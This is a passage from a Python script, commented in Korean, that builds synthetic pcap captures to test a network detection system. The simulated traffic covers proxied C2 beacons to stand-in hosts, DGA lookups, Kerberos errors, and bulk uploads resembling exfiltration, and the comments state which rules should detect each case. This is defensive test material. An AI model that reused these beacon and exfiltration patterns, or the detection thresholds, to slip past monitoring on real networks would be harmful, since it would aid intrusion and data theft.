    xid = RNG.randint(1, 2**31)
    req = [("message-type", "request"), ("requested_addr", cli_ip), ("client_id", b"\x01" + mac), ("hostname", hostname.encode())]
    if vendor:
        req.append(("vendor_class_id", vendor.encode()))
    for src, dst, op, opts, yi in [(relay, server, 1, req, "0.0.0.0"),
                                   (server, relay, 2, [("message-type", "ack"), ("server_id", server), ("lease_time", 86400)], cli_ip)]:
        cap.add(cap.l3(src, dst) / UDP(sport=67, dport=67) / BOOTP(op=op, xid=xid, yiaddr=yi, giaddr=relay, chaddr=mac + b"\x00" * 10)
                / DHCP(options=opts + ["end"]), t)
        t += 0.01
    return t


def gen_asset_device_class(out):
    """자산 장비 유형(10.0.58.x). 웹 서버 .2(nginx, OS 모름)에 HTTP 요청: .10 iPhone, .11 iPad, .12 안드로이드 폰 브라우저,
    .13 안드로이드 태블릿 브라우저(Mobile 없음), .14 안드로이드 앱(Dalvik), .15 Apple 연결 확인(captive.apple.com),
    .16 Windows 브라우저 -> IIS 서버 .30. DHCP 이름: .20 LAPTOP-, .21 DESKTOP-, .22 MacBook-Pro."""
    cap = Capture()
    t = T0 + 1
    uas = [("10.0.58.10", "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1", "10.0.58.2", "intranet"),
           ("10.0.58.11", "Mozilla/5.0 (iPad; CPU OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1", "10.0.58.2", "intranet"),
           ("10.0.58.12", "Mozilla/5.0 (Linux; Android 14; SM-S921N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36", "10.0.58.2", "intranet"),
           ("10.0.58.13", "Mozilla/5.0 (Linux; Android 13; SM-X710) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", "10.0.58.2", "intranet"),
           ("10.0.58.14", "Dalvik/2.1.0 (Linux; U; Android 14; SM-S921N Build/UP1A.231005.007)", "10.0.58.2", "intranet"),
           ("10.0.58.15", "CaptiveNetworkSupport-481.80.2 wispr", "10.0.58.2", "captive.apple.com"),
           ("10.0.58.16", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", "10.0.58.30", "portal")]
    for cli, ua, srv, host in uas:
        server = "Microsoft-IIS/10.0" if srv == "10.0.58.30" else "nginx"
        req = ("GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n\r\n" % (host, ua)).encode()
        t = http_server_reply(cap, cli, srv, 80, req, server, t + 1)
    for ip, name, vendor, mac in [("10.0.58.20", "LAPTOP-AB12CD3", "MSFT 5.0", "3c5282580020"), ("10.0.58.21", "DESKTOP-9XY8Z7Q", "MSFT 5.0", "3c5282580021"),
                                  ("10.0.58.22", "MacBook-Pro", "", "3c5282580022")]:
        t = dhcp_ack_relay(cap, "10.0.58.1", "10.0.58.67", ip, bytes.fromhex(mac), name, vendor, t + 1)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "asset_device_class.pcap"))


# --------------------------------------------------------------------------- 07·09·24·30·33 명시적 프록시 경유 C2·AI

def proxy_tls(cap, src, proxy, t, target, tport=443, sni="", cert=None, up=200, down=100, upload=0, pport=3128):
    """PC -> 프록시: CONNECT 대상:포트 -> 200 -> TLS. sni="" 면 대상 이름, None 이면 SNI 없음."""
    s = Tcp(cap, src, proxy, pport)
    t = s.handshake(t)
    req = "CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\nUser-Agent: Mozilla/5.0\r\n\r\n" % (target, tport, target, tport)
    t = s.client_send(req.encode(), t)
    t = s.server_send(b"HTTP/1.1 200 Connection established\r\n\r\n", t + 0.01)
    t = s.client_send(client_hello(target if sni == "" else sni), t + 0.01)
    t = s.server_send(server_hello(cert_der=cert), t + 0.02)
    t = s.client_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.server_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.client_send(tls_record(23, rand_bytes(up)), t + 0.01)
    if upload:
        t = s.client_send(tls_record(23, rand_bytes(200)), t + 1, skip=upload)
    t = s.server_send(tls_record(23, rand_bytes(down)), t + 0.05)
    return s.close(t + 0.01)


def proxy_http(cap, src, proxy, t, hosts, pport=3128):
    """PC -> 프록시 평문 HTTP 연결 하나에 절대 URL 요청 여러 개(hosts 순서대로)."""
    s = Tcp(cap, src, proxy, pport)
    t = s.handshake(t)
    for h in hosts:
        req = "GET http://%s/check HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nProxy-Connection: keep-alive\r\n\r\n" % (h, h)
        t = s.client_send(req.encode(), t + 0.05)
        t = s.server_send(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok", t + 0.02)
    return s.close(t + 0.01)


def gen_proxy_c2(out):
    """명시적 프록시(10.0.60.5:3128, 내부 대역) 경유 C2·AI(07·09·24·30·33).
    .10 CONNECT cdn.sync-relay.net 60초마다 같은 크기 40회(30 탐지, proxy_aware_beacon 일 때).
    .11 CONNECT update.code.visualstudio.com 60초마다 40회(30, 기본 예외 목록으로 빠짐).
    .12 평문 HTTP 30초마다 연결 14개, 연결마다 beacon.relay-check.net 2회 + 프록시 자신(PAC) 1회(07 탐지, 30초 주기).
    .13 프록시 자신(PAC)만 30초마다 14회(07 미탐). .14 첫 요청을 못 본 프록시 연결 60초마다 40회(목적지 모름, 30 미탐).
    .15 평문 HTTP www.msftconnecttest.com 30초마다 14회(07, 기본 예외 목록으로 빠짐).
    .16 CONNECT 93.184.215.170:443, SNI 없음 + 자체서명(09 탐지). .17 CONNECT files.relay-drop.net:4444(24 탐지),
    .18 CONNECT www.example.com:443(24 미탐). .19 CONNECT api.openai.com 12MB 업로드(33 탐지)."""
    cap = Capture()
    P = "10.0.60.5"
    t0 = T0 + 1
    for i in range(40):
        proxy_tls(cap, "10.0.60.10", P, t0 + 60 * i, "cdn.sync-relay.net", up=300, down=1200)
        proxy_tls(cap, "10.0.60.11", P, t0 + 2 + 60 * i, "update.code.visualstudio.com", up=400, down=900)
        proxy_upload(cap, "10.0.60.14", P, t0 + 4 + 60 * i, "", connect=False)
    for i in range(14):
        proxy_http(cap, "10.0.60.12", P, t0 + 6 + 30 * i, ["beacon.relay-check.net", "beacon.relay-check.net", P])
        proxy_http(cap, "10.0.60.13", P, t0 + 8 + 30 * i, [P])
        proxy_http(cap, "10.0.60.15", P, t0 + 10 + 30 * i, ["www.msftconnecttest.com"])
    proxy_tls(cap, "10.0.60.16", P, t0 + 500, "93.184.215.170", sni=None, cert=self_signed_cert_der("c2.invalid"))
    proxy_tls(cap, "10.0.60.17", P, t0 + 510, "files.relay-drop.net", tport=4444)
    proxy_tls(cap, "10.0.60.18", P, t0 + 520, "www.example.com")
    proxy_tls(cap, "10.0.60.19", P, t0 + 530, "api.openai.com", upload=12 * 1000 * 1000)
    cap.tick(T0 + 2700)
    cap.write(os.path.join(out, "proxy_c2.pcap"))


def gen_krb_tgs_error(out):
    """TGS 오류는 비밀번호 실패가 아니다: 비활성 계정이 캐시된 TGT 로 서비스 티켓을 요청하면 KDC 가
    KRB-ERROR 18(CLIENT_REVOKED)을 cname 과 함께 돌려준다. 같은 연결에 AS-REQ 가 없으므로 오류의 cname 으로
    세던 경로에서 무차별 대입·스프레이로 잘못 세었다.
      .5  비활성 계정 하나로 TGS 25번 -> 오류 18 25번(무차별 대입 기준 20번)
      .6  비활성 계정 12개로 TGS 각 1번 -> 오류 18 12번(스프레이 기준 고유 계정 10개)
    """
    cap = Capture()
    t = T0
    spn = "cifs/fs01.corp.example"
    for _ in range(25):
        t = krb_udp(cap, "10.0.70.5", tgs_req(t, spn), krb_error(t, 18, "svc_disabled", sname=("cifs", "fs01.corp.example")), t + 1)
    for i in range(12):
        t = krb_udp(cap, "10.0.70.6", tgs_req(t, spn), krb_error(t, 18, "old_user%02d" % i, sname=("cifs", "fs01.corp.example")), t + 1)
    cap.tick(t + 700)
    cap.write(os.path.join(out, "krb_tgs_error.pcap"))


def gen_domain_fp(out):
    """12 클라우드 목록·등록 도메인 추출(2026-11 점검 4·5번).
    업로드(10MB 6번, 70초 간격: 14 의 1분 합계에는 닿지 않고 12 의 1시간 합계 50MB 는 넘음)
      .5  일반 AWS API(로그·모니터링·SSM 등, 모두 *.amazonaws.com) -> 12 미탐(전에는 amazonaws.com 한 서비스로 누적돼 탐지)
      .6  일반 Google API(fcm·update 등 *.googleapis.com) -> 12 미탐(전에는 googleapis.com 로 누적돼 탐지)
      .7  S3 버킷(가상 호스트·리전) -> 12 탐지(서비스 s3.amazonaws.com)
      .8  Azure Blob -> 12 탐지
    DGA(무작위 라벨 NXDOMAIN 60건)
      .20 무작위 라벨 + com.vn(공용 접미사 목록에 없는 국가 2단계) -> 13 탐지(전에는 등록 라벨이 com 이라 미탐)
      .21 무작위 라벨 + duckdns.org(동적 DNS) -> 13 탐지(전에는 등록 라벨이 duckdns 라 미탐)
    """
    mb = 1024 * 1024
    cap = Capture()
    t = T0
    aws = ["logs", "monitoring", "ssm", "ec2messages", "firehose", "kinesis"]
    gapi = ["fcm", "update", "android", "play", "firebaseinstallations", "clients6"]
    for i in range(6):
        b = T0 + 1 + i * 70
        tls_session(cap, "10.0.81.5", "93.184.216.%d" % (10 + i), b, sni="%s.us-east-1.amazonaws.com" % aws[i], upload_skip=10 * mb)
        tls_session(cap, "10.0.81.6", "93.184.216.%d" % (20 + i), b + 5, sni="%s.googleapis.com" % gapi[i], upload_skip=10 * mb)
        tls_session(cap, "10.0.81.7", "93.184.216.30", b + 10, sni="nsm-bucket.s3.us-west-2.amazonaws.com", upload_skip=10 * mb)
        tls_session(cap, "10.0.81.8", "93.184.216.31", b + 15, sni="nsmbackup.blob.core.windows.net", upload_skip=10 * mb)
    for i in range(60):
        dns_exchange(cap, "10.0.81.20", "www." + rand_label(10) + ".com.vn", 3, t + 2 + i * 2)
        dns_exchange(cap, "10.0.81.21", rand_label(10) + ".duckdns.org", 3, t + 2.5 + i * 2)
    cap.tick(T0 + 75 * 60)
    cap.write(os.path.join(out, "domain_fp.pcap"))


def gen_exfil_multi_dst(out):
    """14 볼륨 집계의 상위 목적지(top_dsts·dst_count)와 nsm_detection 대상(victims).
    .10 직접 연결로 1분 안에 512KB(.43)·2MB(.42)·3MB(.41)·5MB(.40) 업로드(합계 10.5MB, 테스트 임계 10MB):
        상위 목적지 .40·.41·.42(보낸 양 순), 고유 목적지 4.
    .11 프록시(10.0.82.5:3128) 경유로 3MB(backup.example.net)·8MB(files.example.org):
        상위 목적지는 이름(files·backup 순), 대상 주소는 비고 목적지 이름(dst_names)에 남는다."""
    mb = 1024 * 1024
    cap = Capture()
    for i, size in enumerate([mb // 2, 2 * mb, 3 * mb, 5 * mb]):
        tls_session(cap, "10.0.82.10", "93.184.216.%d" % (43 - i), T0 + 1 + i * 5,
                    sni="up%d.example.com" % (43 - i), upload_skip=size)
    proxy_upload(cap, "10.0.82.11", "10.0.82.5", T0 + 2, "backup.example.net", upload=3 * mb)
    proxy_upload(cap, "10.0.82.11", "10.0.82.5", T0 + 12, "files.example.org", upload=8 * mb)
    cap.tick(T0 + 300)
    cap.write(os.path.join(out, "exfil_multi_dst.pcap"))


GENERATORS = [gen_port_scan, gen_host_scan, gen_smb, gen_rdp, gen_ssh, gen_beacon,
              gen_tls_c2, gen_exfil, gen_volume, gen_dga, gen_chain, gen_dns_tunnel, gen_web_attack,
              gen_ntlm_spray, gen_kerberos, gen_outbound_smb,
              gen_winrm_dcom, gen_smb_ransomware,
              gen_name_poisoning, gen_dcsync,
              gen_nonstd_port, gen_chain_full,
              gen_chain_ext, gen_meta_export, gen_meta_summary, gen_meta_dedup,
              gen_meta_dns_qtypes, gen_lateral_auth, gen_quic, gen_service_ports, gen_ptr_classless, gen_unknown_proto,
              gen_bruteforce, gen_heartbleed, gen_dns_elb, gen_web_xss_bf,
              gen_killchain_story, gen_heartbleed_long,
              gen_detect_gap, gen_bruteforce_long, gen_scan_types, gen_tls_beacon_long,
              gen_scan_reverse, gen_ai_threats, gen_scan_rounds, gen_ad_attacks, gen_story_meta,
              gen_story_meta_base, gen_story_meta_resolver,
              gen_story_meta_active, gen_report_assets,
              gen_report_assets_routed, gen_mds_agent, gen_exfil_proxy, gen_ioc, gen_proxy_learn,
              gen_asset_krb_spn, gen_asset_http_server, gen_dhcp_relay, gen_agent_policy,
              gen_asset_fingerprint, gen_asset_banners, gen_asset_device_class, gen_proxy_c2, gen_krb_tgs_error, gen_domain_fp,
              gen_exfil_multi_dst]


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("outdir")
    args = ap.parse_args()
    os.makedirs(args.outdir, exist_ok=True)
    for g in GENERATORS:
        g(args.outdir)
    for f in sorted(os.listdir(args.outdir)):
        if f.endswith(".pcap"):
            print("%-28s %8d bytes" % (f, os.path.getsize(os.path.join(args.outdir, f))))


if __name__ == "__main__":
    main()
